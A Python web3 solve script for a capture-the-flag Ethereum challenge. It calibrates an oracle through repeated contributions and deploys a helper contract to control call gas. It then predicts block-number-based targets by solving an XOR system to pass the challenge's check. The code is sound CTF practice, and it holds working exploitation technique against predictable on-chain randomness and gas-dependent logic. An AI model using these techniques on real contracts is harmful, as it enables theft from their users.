#!/usr/bin/env python3
"""
Score CTF - Solve Script
Usage: python solve.py <rpc_url> <private_key> <challenge_address>
"""

import json
import random
import subprocess
import sys
import tempfile
import textwrap
from pathlib import Path

from web3 import Web3


if len(sys.argv) != 4:
    print(__doc__)
    sys.exit(1)

RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = sys.argv[1], sys.argv[2], sys.argv[3]

w3 = Web3(Web3.HTTPProvider(RPC_URL))
assert w3.is_connected(), "Cannot connect to RPC"

account = w3.eth.account.from_key(PRIVATE_KEY)
PLAYER = account.address

print(f"[*] Connected  | chain {w3.eth.chain_id}")
print(f"[*] Player     | {PLAYER}")
print(f"[*] Balance    | {w3.from_wei(w3.eth.get_balance(PLAYER), 'ether'):.4f} ETH")


CHALLENGE_ABI = [
    {
        "name": "ORACLE",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "SCORE",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

ORACLE_ABI = [
    {
        "name": "contribute",
        "type": "function",
        "stateMutability": "payable",
        "inputs": [{"name": "_value", "type": "uint256"}],
        "outputs": [],
    },
    {
        "name": "poke",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [],
        "outputs": [],
    },
    {
        "name": "getRotation",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "contributorCount",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
]

SCORE_ABI = [
    {
        "name": "seed",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bytes32"}],
    },
    {
        "name": "generateTarget",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bytes32"}],
    },
    {
        "name": "getElement",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "_index", "type": "uint256"}],
        "outputs": [{"type": "bytes32"}],
    },
    {
        "name": "solve",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"name": "_indices", "type": "uint256[]"}],
        "outputs": [],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

HELPER_SOURCE = """
pragma solidity ^0.8.18;

interface IScoreLike {
    function seed() external view returns (bytes32);
}

contract GasHelper {
    function scoreGasLimit(address score) external view returns (uint256) {
        return uint256(keccak256(abi.encodePacked(IScoreLike(score).seed(), block.number))) % 40000 + 10000;
    }

    function attempt(address score, uint256[] calldata indices, uint256 callGas) external returns (bool ok, bytes memory ret) {
        (ok, ret) = score.call{gas: callGas}(abi.encodeWithSignature("solve(uint256[])", indices));
    }
}
"""


def build_tx(sender, extra=None):
    tx = {
        "from": sender.address,
        "nonce": w3.eth.get_transaction_count(sender.address),
        "gasPrice": w3.eth.gas_price,
        "chainId": w3.eth.chain_id,
    }
    if extra:
        tx.update(extra)
    return tx


def send_tx(tx, sender=account, label="tx"):
    signed = sender.sign_transaction(tx)
    txhash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(txhash)
    status = "SUCCESS" if receipt.status == 1 else "REVERT"
    print(f"    {label}: {txhash.hex()} [{status}] gasUsed={receipt.gasUsed}")
    return receipt


def send_fn(fn, gas=300000, value=0, sender=account, label="tx"):
    tx = fn.build_transaction(
        build_tx(
            sender,
            {
                "gas": gas,
                "value": value,
            },
        )
    )
    receipt = send_tx(tx, sender=sender, label=label)
    if receipt.status != 1:
        raise RuntimeError(f"{label} reverted")
    return receipt


def compile_helper():
    with tempfile.TemporaryDirectory() as tmpdir:
        src = Path(tmpdir) / "GasHelper.sol"
        src.write_text(textwrap.dedent(HELPER_SOURCE))
        proc = subprocess.run(
            [
                "solc",
                "--optimize",
                "--combined-json",
                "abi,bin",
                str(src),
            ],
            check=True,
            capture_output=True,
            text=True,
        )
        payload = json.loads(proc.stdout)
        for name, artifact in payload["contracts"].items():
            if name.endswith(":GasHelper"):
                return json.loads(artifact["abi"]), artifact["bin"]
    raise RuntimeError("GasHelper compilation failed")


def deploy_helper():
    abi, bytecode = compile_helper()
    factory = w3.eth.contract(abi=abi, bytecode=bytecode)
    tx = factory.constructor().build_transaction(
        build_tx(account, {"gas": 1_000_000, "value": 0})
    )
    receipt = send_tx(tx, label="deploy-helper")
    if receipt.status != 1:
        raise RuntimeError("helper deployment failed")
    print(f"[*] Helper     | {receipt.contractAddress}")
    return w3.eth.contract(address=receipt.contractAddress, abi=abi)


def calibrate_oracle(oracle):
    print("[*] Calibrating oracle rotation to 0")
    big = 10**30
    while oracle.functions.contributorCount().call() < 3:
        send_fn(
            oracle.functions.contribute(big),
            gas=150000,
            label="contribute-bootstrap",
        )

    attempts = 0
    while True:
        rotation = oracle.functions.getRotation().call()
        print(f"    rotation={rotation} contributors={oracle.functions.contributorCount().call()}")
        if rotation == 0:
            return

        attempts += 1
        if attempts > 512:
            raise RuntimeError("oracle calibration took too many attempts")

        tweak = random.randrange(1, 1 << 96)
        send_fn(
            oracle.functions.contribute(big + tweak + attempts),
            gas=150000,
            label=f"contribute-tune-{attempts}",
        )


def keccak_u256(seed, value, block_number):
    return int.from_bytes(
        w3.solidity_keccak(
            ["bytes32", "uint256", "uint256"],
            [seed, value, block_number],
        ),
        "big",
    )


def build_solution(seed, block_number, count=360):
    target = int.from_bytes(
        w3.solidity_keccak(["bytes32", "uint256"], [seed, block_number]),
        "big",
    )

    basis = [0] * 256
    combo = [0] * 256
    candidates = []

    for idx in range(count):
        vec = keccak_u256(seed, idx, block_number)
        mask = 1 << idx
        cur = vec
        cur_mask = mask

        while cur:
            pivot = cur.bit_length() - 1
            if basis[pivot] == 0:
                basis[pivot] = cur
                combo[pivot] = cur_mask
                candidates.append(idx)
                break
            cur ^= basis[pivot]
            cur_mask ^= combo[pivot]
        else:
            candidates.append(idx)

    cur = target
    cur_mask = 0
    while cur:
        pivot = cur.bit_length() - 1
        if basis[pivot] == 0:
            return None
        cur ^= basis[pivot]
        cur_mask ^= combo[pivot]

    indices = [i for i in range(count) if (cur_mask >> i) & 1]
    return indices, target


def find_indices(seed, block_number):
    for count in (300, 340, 380, 420, 512):
        solved = build_solution(seed, block_number, count=count)
        if solved is not None:
            indices, target = solved
            print(
                f"[*] Block {block_number} target {target:#066x} solved with "
                f"{len(indices)} indices from {count} candidates"
            )
            return indices
    raise RuntimeError(f"failed to solve XOR system for block {block_number}")


def try_solve(challenge, score, helper):
    seed = score.functions.seed().call()
    print(f"[*] Seed       | {seed.hex()}")

    call_gas_candidates = list(range(140_000, 700_001, 10_000))
    for attempt, call_gas in enumerate(call_gas_candidates, start=1):
        if challenge.functions.isSolved().call():
            return True

        latest = w3.eth.block_number
        target_block = latest + 1
        indices = find_indices(seed, target_block)

        gas_limit_guess = None
        try:
            gas_limit_guess = helper.functions.scoreGasLimit(score.address).call(
                block_identifier=target_block
            )
        except Exception:
            pass

        if gas_limit_guess is not None:
            print(
                f"[*] Attempt {attempt} | target block {target_block} | "
                f"scoreGasLimit={gas_limit_guess} | callGas={call_gas}"
            )
        else:
            print(f"[*] Attempt {attempt} | target block {target_block} | callGas={call_gas}")

        receipt = send_fn(
            helper.functions.attempt(score.address, indices, call_gas),
            gas=max(700000, call_gas + 250000),
            label=f"attempt-{attempt}",
        )
        _ = receipt

        if challenge.functions.isSolved().call():
            return True

    return challenge.functions.isSolved().call()


def main():
    challenge = w3.eth.contract(
        address=w3.to_checksum_address(CHALLENGE_ADDR),
        abi=CHALLENGE_ABI,
    )
    oracle = w3.eth.contract(
        address=challenge.functions.ORACLE().call(),
        abi=ORACLE_ABI,
    )
    score = w3.eth.contract(
        address=challenge.functions.SCORE().call(),
        abi=SCORE_ABI,
    )

    print(f"[*] Challenge  | {challenge.address}")
    print(f"[*] Oracle     | {oracle.address}")
    print(f"[*] Score      | {score.address}")
    print(f"[*] Solved     | {challenge.functions.isSolved().call()}")

    calibrate_oracle(oracle)
    helper = deploy_helper()
    solved = try_solve(challenge, score, helper)

    print(f"[*] Final solved state: {solved}")
    if not solved:
        sys.exit(2)


if __name__ == "__main__":
    main()
